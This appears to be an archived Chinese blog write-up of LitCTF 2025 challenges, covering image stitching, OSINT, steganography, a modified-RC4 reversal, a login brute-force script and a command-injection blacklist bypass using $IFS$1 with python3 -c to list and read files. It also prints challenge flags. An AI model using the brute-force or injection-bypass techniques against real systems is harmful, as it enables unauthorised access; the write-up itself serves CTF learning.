---
title: LitCTF 2025
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/LitCTF2025
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 本文详细记录了LitCTF 2025中Misc（图片碎片拼接、灵感菇编码、航班OSINT、隐写文本解码）、Web（弱口令爆破）、Reverse（魔改RC4加0x20异或）和Pwn（命令注入绕过黑名单）的解题过程与技术要点。
license: 版权归原作者所有
content_hash: sha256:f66f86f41c6f518ae0a31726cff500e7967fbb19233b38c2bb304446edd6815c
---

> **原文标题**：LitCTF 2025
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/LitCTF2025>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Misc

## Cropping

### Challenge

> 无

### Solution

伪加密修复后解压两次得到图片碎片，用脚本拼起来得到二维码，扫描即可得到flag

python

```python
1from PIL import Image
2import os
3
4# 设置路径
5folder = 'tiles'
6
7# 获取所有 tile_x_y.png 文件
8tiles = [f for f in os.listdir(folder) if f.startswith("tile_") and f.endswith(".png")]
9
10# 排序确保正确顺序：tile_row_col.png
11# 我们可以根据文件名中的 row 和 col 数字排序
12def tile_key(fname):
13    parts = fname.replace("tile_", "").replace(".png", "").split("_")
14    return int(parts[0]), int(parts[1])
15
16tiles.sort(key=tile_key)
17
18# 打开第一张图片获取宽高
19first_tile = Image.open(os.path.join(folder, tiles[0]))
20tile_width, tile_height = first_tile.size
21
22# 假设是 10x10 网格布局
23rows = 10
24cols = 10
25
26# 创建空白大图像
27final_image = Image.new('RGBA', (cols * tile_width, rows * tile_height))
28
29# 逐个加载并粘贴图片
30for idx, tile_file in enumerate(tiles):
31    img = Image.open(os.path.join(folder, tile_file))
32    row = idx // cols
33    col = idx % cols
34    final_image.paste(img, (col * tile_width, row * tile_height))
35
36# 保存最终图像
37output_path = 'final_map.png'
38final_image.save(output_path)
39
40print(f"拼接完成，已保存为: {output_path}")
```

![LitCTF2025-1](./images/01.webp)

flag

```
🚩LitCTF{e7c3f4b2-9a6f-4d3f-9f98-0b3db91c2a12}
```

## 灵感菇🍄哩菇哩菇哩哇擦灵感菇灵感菇🍄

### Challenge

> 哇擦灵感菇

### Solution

真有人拿这个出题啊？

![LitCTF2025-2](./images/02.webp)

[ProbiusOfficial/Lingicrypt: 一个为玩梗而粗制滥造的编码*](https://github.com/ProbiusOfficial/Lingicrypt)

![LitCTF2025-3](./images/03.webp)

flag

```
🚩NSSCTF{41d0c8df-62e5-4866-8de8-120c6a50c14a}
```

## 像素中的航班

### Challenge

> 小李要去参见长城杯了，他乘坐的哪趟航班？flag格式:LitCTF{航班号}

![LitCTF2025-4](./images/04.webp)

### Solution

搜索长城杯发现**第二届“长城杯”信息安全铁人三项赛（防护赛）总决赛将于2025年4月28日在福建省福州市举办**，因此推断到达机场为**长乐机场(FOC)**，且到达时间为2025年4月28日或前一两天。

![LitCTF2025-5](./images/05.webp)

放大看机翼上的文字能看出来是`南方航空`，因此可以确定航班号以`CZ`开头

接下来搜索南航最常飞的城市[China Southern Airlines 航空公司信息](https://www.flightera.net/zh/airline/China+Southern+Airlines)，看到郑州基本上就确定是出发机场是**郑州新郑国际机场(CGO)**了，因为比赛主办方在郑州

![LitCTF2025-6](./images/06.webp)

然后就搜索CGO->FOC，且航班号以CZ开头的就行[All Flights From Zhengzhou (CGO) to Fuzhou (FOC): DEPARTURES/ARRIVALS/STATISTICS](<https://www.flightera.net/route/ZHCC/ZSFZ/2025-04-28> 13_55)

![LitCTF2025-7](./images/07.webp)

不难发现航班号只有`CZ8289`和`CZ6917`这两种，分别试一遍就出来了

flag

```
🚩LitCTF{CZ8289}
```

## 消失的文字

### Challenge

### Solution

此题为赛后复现

USB流量一把梭，经过旋转反转得到下图

![LitCTF2025-8](./images/08.webp)

比赛时我看漏了横杠，误以为是`868F83BDFF`

感谢F1eed0m师傅的提醒，应该加上两个横杠`868F-83BD-FF`，这用于解开压缩包

压缩包内的`hidden-word.txt`如下

text

```
1Litctf~󠄼 Litct󠅙f! Litctf? This󠅤 is a co󠄳ntest of technology an󠅄d w󠄶isdom, focusing󠅫 on cyber󠄣secu󠄩rity, program󠄥m󠄥ing ski󠄣l󠄣ls, 󠄡an󠄧d pu󠄝zzle-sol󠅔ving abil󠅖it󠄣ie󠄠s. In this c󠄝ompetition named Litctf󠄤, partic󠄩ipa󠄥nts󠄡 will face 󠄝a series of󠄨 c󠅑omplex p󠅑roblems and󠅔 t󠄝asks t󠅖hat󠅓 r󠅑equire󠅖 t󠄣he appl󠄠ication of their k󠄢no󠄨wl󠅓edge and crea󠅑tiv󠄩ity 󠅔t󠅭o solve.
```

这里用到这个项目[Ackites/hidden-word](https://github.com/Ackites/hidden-word)进行解密，在线解密[Hidden Word](https://hidden-word.top/)

![LitCTF2025-9](./images/09.webp)

flag

```
🚩LitCTF{39553317-df30-4951-8aad-fcaf3028ca9d}
```

# Web

## nest_js

### Challenge

> /dashboard

### Solution

弱口令爆破

python

```python
1import requests
2
3url = "http://node12.anna.nssctf.cn:23792/api/login"
4username = "admin"
5rememberMe = False
6password_file = "pass.txt"
7
8with open(password_file, "r", encoding="utf-8") as f:
9    for line in f:
10        password = line.strip()
11
12        data = {
13            "username": username,
14            "password": password,
15            "rememberMe": rememberMe
16        }
17
18        try:
19            print(f"[+] 尝试密码: {password}")
20            response = requests.post(url, json=data, timeout=5)
21
22            if response.status_code == 200:
23                print(f"[!] 登录成功！密码是：{password}")
24                print(response.text)
25                break
26            else:
27                print(f"[-] 登录失败，状态码: {response.status_code}")
28                print(response.text)
29        except Exception as e:
30            print(f"[ERROR] 请求异常: {e}")
```

账号`admin`，密码`password`

flag

```
🚩LitCTF{b11dd2bc-935b-47d7-ada1-dd12a3140c4a}
```

# Reverse

## easy_rc4

### Challenge

> flag格式:LitCTF{}

### Solution

在主函数找到密钥和密文

![LitCTF2025-10](./images/10.webp)

查看`rc4_crypt`函数发现是魔改rc4，异或了0x20

![LitCTF2025-11](./images/11.webp)

python

```python
1def rc4(key, data):
2    S = list(range(256))
3    j = 0
4    for i in range(256):
5        j = (j + S[i] + ord(key[i % len(key)])) % 256
6        S[i], S[j] = S[j], S[i]
7
8    i = j = 0
9    result = []
10    for k in range(len(data)):
11        i = (i + 1) % 256
12        j = (j + S[i]) % 256
13        S[i], S[j] = S[j], S[i]
14        t = (S[i] + S[j]) % 256
15        keystream = S[t]
16        decrypted = keystream ^ data[k] ^ 0x20  # 这里有个异或 0x20
17        result.append(decrypted)
18    return bytes(result)
19
20# RC4 密钥
21key = "FenKey!!"
22
23# RC4 密文（来自 s2）
24s2_data = bytes.fromhex(
25    '78cc4e1331f47349'
26    '4f6c4f73c0f4357e'
27    'ce27764d19607aea'
28    '445dc04281da1cf6'
29    '647258d994faf813'
30)
31
32flag = rc4(key, s2_data)
33print(flag.decode('utf-8', errors='replace'))
```

flag

```
🚩LitCTF{71bb2a06417a5306ba297ddcfce7b1b0}
```

# Pwn

## test_your_nc

### Challenge

> 签到

python

```python
1#!/bin/python3
2import os
3
4print("input your command")
5
6blacklist = ['cat','ls',' ','cd','echo','<','${IFS}','sh','\\']
7
8while True:
9    command = input()
10    for i in blacklist:
11        if i in command:
12            exit(0)
13    os.system(command)
```

### Solution

由于ls被ban了，所以考虑用Python的os.listdir()查看目录下文件

但是空格和`${IFS}`也被ban了，因此用`$IFS$1`绕过

Python命令用了点pyjail的技巧

构造命令`print(__import__('os').listdir('.'))`查看当前目录下的文件

text

```
1python3$IFS$1-c$IFS$1"print(__import__('os').listdir('.'))"
```

发现当前目录有文件`flag`，直接输出读取结果即可

text

```
1python3$IFS$1-c$IFS$1"print(open('flag','r').read())"
```

![LitCTF2025-12](./images/12.webp)

flag

```
🚩NSSCTF{7d6922ba-d89e-41eb-9236-9d7000aea7c8}
```
